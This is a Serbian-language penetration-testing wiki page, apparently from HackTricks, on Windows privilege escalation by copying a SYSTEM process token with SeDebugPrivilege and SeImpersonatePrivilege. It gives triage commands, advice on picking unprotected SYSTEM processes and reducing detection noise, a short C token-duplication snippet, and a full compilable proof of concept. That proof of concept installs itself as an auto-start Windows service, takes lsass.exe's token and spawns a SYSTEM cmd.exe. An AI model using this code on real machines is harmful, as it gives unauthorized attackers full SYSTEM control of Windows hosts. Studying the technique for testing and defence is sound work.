# <span class="translation-source-anchor" id="sedebug--seimpersonate---copy-token"></span>SeDebug + SeImpersonate – kopiranje tokena

{{#include ../../banners/hacktricks-training.md}}

Ова страница обрађује варијанту **ручне крађе токена** , у којој контекст **високог интегритета** који већ има **`SeDebugPrivilege`** и **`SeImpersonatePrivilege`** отвара одговарајући **SYSTEM** процес, **дуплира његов токен** и **покреће нови процес** помоћу тог токена.

Ако вам треба само брза `SYSTEM` командна линија из привилегованог администраторског процеса, погледајте и:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

Ако **немате** приступ преко ручке процеса, али имате **`SeImpersonatePrivilege`**, приступ преко **именоване цеви / Potato** обично је једноставнији:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Brza trijaža

Пре него што испробате копирање токена, проверите да ли је тренутни процес већ у одговарајућем контексту:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege"
```

Notes:

- **`SeDebugPrivilege`** вам омогућава да отворите многе **незаштићене** SYSTEM процесе чак и када би вас њихова DACL листа дозвола обично блокирала.
- **`SeImpersonatePrivilege`** је оно што касније омогућава практичну употребу функције **`CreateProcessWithTokenW`** .
- Ако вам копирање токена даје само слаб или филтриран SYSTEM токен, украдите га из **другог SYSTEM процеса**.

## <span class="translation-source-anchor" id="pick-the-target-process-carefully"></span>Пажљиво изаберите циљни процес

Ова техника се обично приказује на примеру процеса **`lsass.exe`**, али на савременом Windows-у то је често **погрешан циљ**:

- Ако је укључена **LSA заштита / RunAsPPL** , процес **`lsass.exe`** је заштићен и обичан администраторски процес и даље неће моћи да га отвори, чак ни са привилегијом `SeDebugPrivilege`.<sup>[[2]](#references)</sup>
- Предност дајте **незаштићеним SYSTEM процесима који нису PPL** , као што су **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`** или рана инстанца процеса **`svchost.exe`** .
- **Заштићени процеси** и неки посебни процеси, као што су **`System`** или **`csrss.exe`** , нису реални циљеви за ову технику из корисничког режима.
- Покрените **Process Hacker / Process Explorer** са повишеним привилегијама и проверите да ли циљни токен заиста има привилегије које желите пре него што га дуплирате.

## <span class="translation-source-anchor" id="api-details-that-matter-in-practice"></span>Детаљи о API-ју који су важни у пракси

Многи јавно доступни PoC примери траже **`PROCESS_ALL_ACCESS`** и **`TOKEN_ALL_ACCESS`**, али то ствара више буке него што је потребно. У пракси:

- Отворите циљни процес само са потребним правима (обично **`PROCESS_QUERY_INFORMATION`** или **`PROCESS_QUERY_LIMITED_INFORMATION`**).
- Отворите токен са правима потребним за креирање процеса: **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**.
- Користите **`DuplicateTokenEx(..., TokenPrimary, ...)`** да бисте направили **примарни токен**; сам токен за имперсонацију није довољан за креирање новог процеса.
- Ако **`CreateProcessWithTokenW`** не успе са грешком **`1314`**, пређите на **`CreateProcessAsUserW`**.
- Ако покрећете из **услуге / сесије 0**, имајте на уму да **`CreateProcessWithTokenW`** оставља подређени процес у **сесији позиваоца**. Ако вам је потребна видљива љуска радне површине, користите **`CreateProcessAsUserW`** и преместите токен у жељену сесију.<sup>[[1]](#references)</sup>

Минимални савремени ток изгледа овако:

```c
HANDLE hp = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
HANDLE hTok = NULL, hDup = NULL;
OpenProcessToken(hp, TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY, &hTok);
DuplicateTokenEx(hTok, MAXIMUM_ALLOWED, NULL,
                 SecurityImpersonation, TokenPrimary, &hDup);
CreateProcessWithTokenW(hDup, LOGON_WITH_PROFILE,
                        L"C:\\Windows\\System32\\cmd.exe",
                        NULL, 0, NULL, NULL, &si, &pi);
```

## <span class="translation-source-anchor" id="full-service-poc"></span>Потпуни PoC као услуга

Следећи код **искоришћава привилегије `SeDebugPrivilege` и `SeImpersonatePrivilege`** да би копирао токен из **процеса који ради као SYSTEM** и има **све привилегије токена**. У овом случају, код се може компајлирати и користити као **бинарна датотека Windows услуге** да би се проверило да ли примитив функционише.<sup>[[3]](#references)</sup>

Главни део **кода у ком се врши ескалација** налази се унутар функције **`Exploit`** . Унутар те функције можете видети да се тражи **`lsass.exe`** , да се **копира његов токен** и да се на крају тај токен користи за покретање новог **`cmd.exe`** са свим привилегијама копираног токена.

На савременим хостовима често ћете желети да замените **`lsass.exe`** другим **SYSTEM процесом који није PPL** , као што је **`winlogon.exe`**, **`wininit.exe`** или **`services.exe`**.

Други процеси који раде као SYSTEM и имају све или већину привилегија токена су: **`services.exe`**, **`svchost.exe`** (неки од првих покренутих), **`wininit.exe`**, **`csrss.exe`**... Имајте на уму да углавном **нећете моћи да копирате токен из заштићеног процеса**.

```c
// From https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html
#include <windows.h>
#include <tlhelp32.h>
#include <tchar.h>
#pragma comment (lib, "advapi32")

TCHAR* serviceName = TEXT("TokenDanceSrv");
SERVICE_STATUS serviceStatus;
SERVICE_STATUS_HANDLE serviceStatusHandle = 0;
HANDLE stopServiceEvent = 0;

//This function will find the pid of a process by name
int FindTarget(const char *procname) {

	HANDLE hProcSnap;
	PROCESSENTRY32 pe32;
	int pid = 0;

	hProcSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (INVALID_HANDLE_VALUE == hProcSnap) return 0;

	pe32.dwSize = sizeof(PROCESSENTRY32);

	if (!Process32First(hProcSnap, &pe32)) {
			CloseHandle(hProcSnap);
			return 0;
	}

	while (Process32Next(hProcSnap, &pe32)) {
			if (lstrcmpiA(procname, pe32.szExeFile) == 0) {
					pid = pe32.th32ProcessID;
					break;
			}
		}

	CloseHandle(hProcSnap);

	return pid;
}


int Exploit(void) {

    HANDLE hSystemToken, hSystemProcess;
	HANDLE dupSystemToken = NULL;
    HANDLE hProcess, hThread;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
	int pid = 0;


    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));

	// open high privileged process
	if ( pid = FindTarget("lsass.exe") )
		hSystemProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
	else
		return -1;

	// extract high privileged token
    if (!OpenProcessToken(hSystemProcess, TOKEN_ALL_ACCESS, &hSystemToken)) {
        CloseHandle(hSystemProcess);
        return -1;
    }

	// make a copy of a token
	DuplicateTokenEx(hSystemToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupSystemToken);

	// and spawn a new process with higher privs
    CreateProcessAsUserA(dupSystemToken, "C:\\windows\\system32\\cmd.exe",
						NULL, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);

    return 0;
}


void WINAPI ServiceControlHandler( DWORD controlCode ) {
	switch ( controlCode ) {
		case SERVICE_CONTROL_SHUTDOWN:
		case SERVICE_CONTROL_STOP:
			serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
			SetServiceStatus( serviceStatusHandle, &serviceStatus );

			SetEvent( stopServiceEvent );
			return;

		case SERVICE_CONTROL_PAUSE:
			break;

		case SERVICE_CONTROL_CONTINUE:
			break;

		case SERVICE_CONTROL_INTERROGATE:
			break;

		default:
			break;
	}
	SetServiceStatus( serviceStatusHandle, &serviceStatus );
}

void WINAPI ServiceMain( DWORD argc, TCHAR* argv[] ) {
	// initialise service status
	serviceStatus.dwServiceType = SERVICE_WIN32;
	serviceStatus.dwCurrentState = SERVICE_STOPPED;
	serviceStatus.dwControlsAccepted = 0;
	serviceStatus.dwWin32ExitCode = NO_ERROR;
	serviceStatus.dwServiceSpecificExitCode = NO_ERROR;
	serviceStatus.dwCheckPoint = 0;
	serviceStatus.dwWaitHint = 0;

	serviceStatusHandle = RegisterServiceCtrlHandler( serviceName, ServiceControlHandler );

	if ( serviceStatusHandle ) {
		// service is starting
		serviceStatus.dwCurrentState = SERVICE_START_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do initialisation here
		stopServiceEvent = CreateEvent( 0, FALSE, FALSE, 0 );

		// running
		serviceStatus.dwControlsAccepted |= (SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_RUNNING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		Exploit();
		WaitForSingleObject( stopServiceEvent, -1 );

		// service was stopped
		serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do cleanup here
		CloseHandle( stopServiceEvent );
		stopServiceEvent = 0;

		// service is now stopped
		serviceStatus.dwControlsAccepted &= ~(SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_STOPPED;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );
	}
}


void InstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CREATE_SERVICE );

	if ( serviceControlManager ) {
		TCHAR path[ _MAX_PATH + 1 ];
		if ( GetModuleFileName( 0, path, sizeof(path)/sizeof(path[0]) ) > 0 ) {
			SC_HANDLE service = CreateService( serviceControlManager,
							serviceName, serviceName,
							SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
							SERVICE_AUTO_START, SERVICE_ERROR_IGNORE, path,
							0, 0, 0, 0, 0 );
			if ( service )
				CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

void UninstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CONNECT );

	if ( serviceControlManager ) {
		SC_HANDLE service = OpenService( serviceControlManager,
			serviceName, SERVICE_QUERY_STATUS | DELETE );
		if ( service ) {
			SERVICE_STATUS serviceStatus;
			if ( QueryServiceStatus( service, &serviceStatus ) ) {
				if ( serviceStatus.dwCurrentState == SERVICE_STOPPED )
					DeleteService( service );
			}
			CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

int _tmain( int argc, TCHAR* argv[] )
{
	if ( argc > 1 && lstrcmpi( argv[1], TEXT("install") ) == 0 ) {
		InstallService();
	}
	else if ( argc > 1 && lstrcmpi( argv[1], TEXT("uninstall") ) == 0 ) {
		UninstallService();
	}
	else  {
		SERVICE_TABLE_ENTRY serviceTable[] = {
			{ serviceName, ServiceMain },
			{ 0, 0 }
		};

		StartServiceCtrlDispatcher( serviceTable );
	}

	return 0;
}
```

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Функција CreateProcessWithTokenW (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [Конфигурисање додатне LSA заштите (Microsoft Learn)](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection)
- [3] [Покретање програма као услуге (cboard.cprogramming.com) – скелет Windows услуге коришћен за PoC](https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html)

{{#include ../../banners/hacktricks-training.md}}
